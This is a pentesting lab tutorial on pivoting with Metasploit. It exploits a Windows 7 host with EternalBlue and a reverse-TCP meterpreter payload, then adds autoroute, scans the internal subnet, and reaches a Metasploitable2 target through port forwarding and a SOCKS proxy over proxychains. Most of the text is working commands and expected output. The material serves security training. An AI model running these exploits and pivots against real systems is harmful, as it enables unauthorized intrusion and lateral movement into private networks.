# Pivoting with Metasploit

Tags: `#pivoting` `#metasploit` `#post-exploitation`

---

## What Is Pivoting?

Pivoting is a technique used in pentesting to access internal networks through a compromised machine (the pivot), allowing you to reach systems not directly accessible from the attacker machine.

---

## Lab Scenario

```
[Kali - Attacker] → [Windows 7 - Pivot] → [Internal Network] → [Metasploitable2 - Target]
```

---

## Step 1 — Gain Initial Access

Get an active session on the pivot machine:

```bash
msfconsole

use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS <PIVOT_IP>
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST <YOUR_IP>
run
```

Verify session:

```bash
sessions
sessions -i 1
```

---

## Step 2 — Identify the Internal Network

Inside meterpreter:

```bash
ipconfig
```

Look for a second IP address on a different subnet (e.g., `10.x.x.x`). This indicates the pivot has access to an internal network.

---

## Step 3 — Configure Pivot (Autoroute)

Background the current session:

```
Ctrl+Z → y
```

Search for autoroute module:

```bash
search autoroute
use post/multi/manage/autoroute
show options
```

Configure and run:

```bash
set SESSION 1
set SUBNET 10.0.0.0
run
```

Expected output:

```
[+] Route added to subnet 10.0.0.0/255.255.255.0 from host's routing table.
```

Verify with:

```bash
route

# IPv4 Active Routing Table:
# Subnet          Netmask         Gateway
# 10.0.0.0        255.255.255.0   Session 1
```

---

## Step 4 — Scan the Internal Network

### Ping sweep

```bash
search ping_sweep
use post/multi/gather/ping_sweep
set RHOSTS 10.0.0.0/24
set SESSION 1
run
```

### TCP port scan

```bash
use auxiliary/scanner/portscan/tcp
set RHOSTS 10.0.0.131
set PORTS 1-10000
run
```

---

## Step 5 — Access the Internal Target

Two options: **Port Forwarding** or **SOCKS Proxy**

---

### Option A — Port Forwarding

Go back to the meterpreter session:

```bash
sessions 1
```

Add a port forwarding rule:

```bash
portfwd add -l 1111 -p 21 -r 10.0.0.131
```

| Flag | Meaning |
|---|---|
| `-l` | Local port to listen on |
| `-p` | Remote port on the target |
| `-r` | Target IP |

Verify:

```bash
portfwd

# Active Port Forwards:
# 1   0.0.0.0:1111   10.0.0.131:21   Forward
```

Now connect from your attacker machine:

```bash
ftp 127.0.0.1 1111
```

---

### Option B — SOCKS Proxy

From msfconsole (outside meterpreter):

```bash
search socks_proxy
use auxiliary/server/socks_proxy
show options
set SRVHOST 127.0.0.1
run
```

Output:

```
[*] Starting the SOCKS proxy server
```

Edit `/etc/proxychains.conf` on your attacker machine:

```bash
sudo nano /etc/proxychains.conf
```

Add at the end:

```
socks5 127.0.0.1 1080
```

Now prefix commands with `proxychains` to route through the pivot:

```bash
proxychains ftp 10.0.0.131
proxychains nmap -sT 10.0.0.131
```

---

## Useful Commands

```bash
background         # background current session
sessions -l        # list active sessions
sessions -i <ID>   # interact with session
route add          # manually add route
route print        # view current routes
```

---

## Common Mistakes

- Not adding the route correctly before scanning
- Forgetting to use `proxychains` with SOCKS proxy
- Using ICMP (ping) when ICMP is blocked by the pivot
- Not verifying the pivot's network interfaces first

---

## Mental Flow

```
1. Compromise machine
2. Identify internal network (ipconfig / ip a)
3. Create route (autoroute)
4. Scan internal network
5. Port forward or set up SOCKS proxy
6. Exploit internal targets
```

---

## Useful Modules

```
post/multi/manage/autoroute
auxiliary/server/socks_proxy
auxiliary/scanner/portscan/tcp
post/multi/gather/ping_sweep
```
